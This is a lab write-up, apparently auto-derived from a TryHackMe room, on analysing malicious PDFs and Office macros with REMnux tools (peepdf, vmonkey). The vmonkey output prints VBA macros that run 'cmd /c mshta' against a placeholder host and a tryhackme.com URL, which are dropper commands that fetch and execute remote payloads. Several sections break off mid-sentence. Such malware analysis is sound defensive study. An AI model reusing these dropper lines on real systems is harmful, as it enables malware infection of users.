# MAL REMnux The Redux

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-398B638176D481BD`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: MAL REMnux The Redux.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/MAL%20REMnux%20The%20Redux.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to the redux of REMnux. Since the release of the previous REMnux room, REMnux has had substantial changes, rendering the previous room outdated and impossible to complete. I have taken the opportunity to recreate the room covering REMnux from scratch, taking a very different approach to ensure you get to use all the facilities that make REMnux unique. How Have I Designed This Room Differently? I've now re-designed the content for this room to get you as hands-on with REMnux and its tools as possible...gone are the days of reading cheatsheets for tasks; it's time for you to get stuck in and see what REMnux is really about. This room isn't designed with point-farming in mind, instead,

## Concept

Welcome to the redux of REMnux. Since the release of the previous REMnux room, REMnux has had substantial changes, rendering the previous room outdated and impossible to complete. I have taken the opportunity to recreate the room covering REMnux from scratch, taking a very different approach to ensure you get to use all the facilities that make REMnux unique. How Have I Designed This Room Differently? I've now re-designed the content for this room to get you as hands-on with REMnux and its tools as possible...gone are the days of reading cheatsheets for tasks; it's time for you to get stuck in and see what REMnux is really about. This room isn't designed with point-farming in mind, instead,

## Objective

Reproduce the documented solution for MAL REMnux The Redux and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. Analysing Malicious PDF's
- 4. Analysing Malicious Microsoft Office Macros
- 4. Analysing Malicious Microsoft Office Macros (command 2)

## Tools

python, strings, file, volatility, autopsy

## Phases

### analysis: 3. Analysing Malicious PDF's

﻿A Blast From the Past We're back at this old chestnut, analysing malicious PDF files. In the previous room, you were analysing a PDF file for potential javascript code. PDF's are capable of containing many more types of code that can be executed without the user's knowledge. This includes: Javascript Python Executables Powershell Shellcode Not only will this task be covering Javascript embeds (like we did previously), but also analysing embedded executables. Looking for Embedded Javascript We p

Documented artifact:
remnux@thm-remnux:~/Tasks/3$ peepdf notsuspicious.pdf 
Warning: PyV8 is not installed!!

File: notsuspicious.pdf
MD5: 2992490eb3c13d8006e8e17315a9190e
SHA1: 75884015d6d984a4fcde046159f4c8f9857500ee
SHA256: 83fefd2512591b8d06cda47d56650f9cbb75f2e8dbe0ab4186bf4c0483ef468a
Size: 28891 bytes
Version: 1.7
Binary: True
Linearized: False
Encrypted: False
Updates: 0
Objects: 18
Streams: 3
URIs: 0
Comments: 0
Errors: 0

Version 0:
        Catalog: 1
        Info: 7
        Objects (18): [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18]
        Streams (3): [4, 15, 18]
                Encoded (2): [15, 18]
        Objects with JS code (1): [6]
        Suspicious elements:
                /OpenAction (1): [1]
                /JS (1): [6]
                /JavaScript (1): [6]

remnux@thm-remnux:~/Tasks/3$ peepdf advert.pdf 
Warning: PyV8 is not installed!!

File: advert.pdf
MD5: 1b79db939b1a77a2f14030f9fd165645
SHA1: e760b618943fe8399ac1af032621b6e7b327a772
SHA2

**Expected:** output confirming that there's Javascript present, but also how it is executed? OpenAction will execute the code when the PDF is launched.

### analysis: 4. Analysing Malicious Microsoft Office Macros

The Change in Focus from APT's Malware infection via malicious macros (or scripts within Microsoft Office products such as Word and Excel) are some of the most successful attacks to date. For example, current APT campaigns such as Emotet, QuickBot infect users by sending seemingly legitimate documents attached to emails i.e. an invoice for business. However, once opened, execute malicious code without the user knowing. This malicious code is often used in what's known as a "dropper attack", wher

```text
remnux@thm-remnux:~/Tasks$ cd 4
remnux@thm-remnux:~/Tasks/4$ ls
DefinitelyALegitInvoice.doc  Taxes2020.doc
remnux@thm-remnux:~/Tasks/4$ vmonkey DefinitelyALegitInvoice.doc 
 _    ___                 __  ___            __             
| |  / (_)___  ___  _____/  |/  /___  ____  / /_____  __  __
| | / / / __ \/ _ \/ ___/ /|_/ / __ \/ __ \/ //_/ _ \/ / / /
| |/ / / /_/ /  __/ /  / /  / / /_/ / / / / ,
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_all_excel_sheets.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_all_excel_sheets.py', '/tmp/tmp_excel_file_4517180779']' returned non-zero exit status 1        
ERROR    Reading in file as Excel with xlrd failed. Can't find workbook in OLE2 compound document                                                   
INFO     Saving dropped analysis artifacts in .//DefinitelyALegitInvoice.doc_artifacts/                                                             
INFO     Parsing VB...
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls 
in file:  - OLE stream: u'Macros/VBA/ThisDocument'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
-------------------------------------------------------------------------------
VBA CODE (with long lines collapsed):
Private Sub DefoLegit()
    Shell ("cmd /c mshta http://{target_ip}:4444/MyDropper.exe")
End Sub
-------------------------------------------------------------------------------
PARSING VBA CODE:
INFO     parsed Sub DefoLegit (): 1 statement(s)
INFO     Reading document variables...
INFO     Reading document comments...
INFO     Reading Shapes object text fields...
INFO     Reading InlineShapes object text fields...
INFO     Reading TextBox and RichEdit object text fields...
INFO     Reading custom document properties...
INFO     Reading embedded object text fields...
INFO     Reading document text and tables...
Traceback (most recent call last):
  File "/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py", line 17, in 
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_doc_text.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py', '--text', '-f', '/tmp/tmp_word_file_5917811720']' returned non-zero exit status 1         
INFO     Reading form variables...

-------------------------------------------------------------------------------
TRACING VBA CODE (entrypoint = Auto*):
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/sType/ResourceEvent'                                                   
INFO     Found possible intermediate IOC (URL): 'http://www.w3.org/1999/02/22-rdf-syntax-ns'                                                        
INFO     Found possible intermediate IOC (URL): 'http://purl.org/dc/elements/1.1/'                                                                  
INFO     Found possible intermediate IOC (URL): 'http://schemas.openxmlformats.org/drawingml/2006/main'                                             
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/mm/'                                                                   
INFO     Found possible intermediate IOC (URL): 'http://{target_ip}:4444/MyDropper.exe'                                                               
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/photoshop/1.0/'                                                                
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/'                                                                      
INFO     Emulating loose statements...
WARNING  No entry points found. Using heuristics to find entry points...
INFO     ACTION: Found Heuristic Entry Point - params 'DefoLegit' - 
INFO     evaluating Sub DefoLegit
INFO     Calling Procedure: Shell("['cmd /c mshta http://{target_ip}:4444/MyDropper.exe']")                                                           
INFO     Shell('cmd /c mshta http://{target_ip}:4444/MyDropper.exe')
INFO     ACTION: Execute Command - params 'cmd /c mshta http://{target_ip}:4444/MyDropper.e
```

**Expected:** show a pop-up for demonstration purposes.

### analysis: 4. Analysing Malicious Microsoft Office Macros (command 2)

The Change in Focus from APT's Malware infection via malicious macros (or scripts within Microsoft Office products such as Word and Excel) are some of the most successful attacks to date. For example, current APT campaigns such as Emotet, QuickBot infect users by sending seemingly legitimate documents attached to emails i.e. an invoice for business. However, once opened, execute malicious code without the user knowing. This malicious code is often used in what's known as a "dropper attack", wher

```text
remnux@thm-remnux:~/Tasks/4$ vmonkey Taxes2020.doc 
 _    ___                 __  ___            __             
| |  / (_)___  ___  _____/  |/  /___  ____  / /_____  __  __
| | / / / __ \/ _ \/ ___/ /|_/ / __ \/ __ \/ //_/ _ \/ / / /
| |/ / / /_/ /  __/ /  / /  / / /_/ / / / / ,
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_all_excel_sheets.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_all_excel_sheets.py', '/tmp/tmp_excel_file_6874051711']' returned non-zero exit status 1        
ERROR    Reading in file as Excel with xlrd failed. Can't find workbook in OLE2 compound document                                                   
INFO     Saving dropped analysis artifacts in .//Taxes2020.doc_artifacts/
INFO     Parsing VB...
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls 
in file:  - OLE stream: u'Macros/VBA/ThisDocument'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
-------------------------------------------------------------------------------
VBA CODE (with long lines collapsed):
Private Sub X544FE()
    Shell ("cmd /c mshta http://tryhackme.com/notac2cserver.sh")
End Sub
-------------------------------------------------------------------------------
PARSING VBA CODE:
INFO     parsed Sub X544FE (): 1 statement(s)
INFO     Reading document variables...
INFO     Reading document comments...
INFO     Reading Shapes object text fields...
INFO     Reading InlineShapes object text fields...
INFO     Reading TextBox and RichEdit object text fields...
INFO     Reading custom document properties...
INFO     Reading embedded object text fields...
INFO     Reading document text and tables...
Traceback (most recent call last):
  File "/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py", line 17, in 
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_doc_text.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py', '--text', '-f', '/tmp/tmp_word_file_6155421071']' returned non-zero exit status 1         
INFO     Reading form variables...

-------------------------------------------------------------------------------
TRACING VBA CODE (entrypoint = Auto*):
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/sType/ResourceEvent'                                                   
INFO     Found possible intermediate IOC (URL): 'http://www.w3.org/1999/02/22-rdf-syntax-ns'                                                        
INFO     Found possible intermediate IOC (URL): 'http://purl.org/dc/elements/1.1/'                                                                  
INFO     Found possible intermediate IOC (URL): 'http://schemas.openxmlformats.org/drawingml/2006/main'                                             
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/mm/'                                                                   
INFO     Found possible intermediate IOC (URL): 'http://tryhackme.com/notac2cserver.sh'                                                             
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/photoshop/1.0/'                                                                
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/'                                                                      
INFO     Emulating loose statements...
WARNING  No entry points found. Using heuristics to find entry points...
INFO     ACTION: Found Heuristic Entry Point - params 'X544FE' - 
INFO     evaluating Sub X544FE
INFO     Calling Procedure: Shell("['cmd /c mshta http://tryhackme.com/notac2cserver.sh']")                                                         
INFO     Shell('cmd /c mshta http://tryhackme.com/notac2cserver.sh')
INFO     ACTION: Execute Command - params 'cmd /c mshta http://tryhackme.com/notac2cserver.sh' - Shell function                                     
INFO     ACTION: Found Heuristic Entry Point - params 'X544FE' - 
INFO     evaluating Sub X544FE
INFO     Calling Procedure: Shell("['cmd /c mshta http://tryh
```

**Expected:** show a pop-up for demonstration purposes.

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `MAL REMnux The Redux.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/MAL%20REMnux%20The%20Redux.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
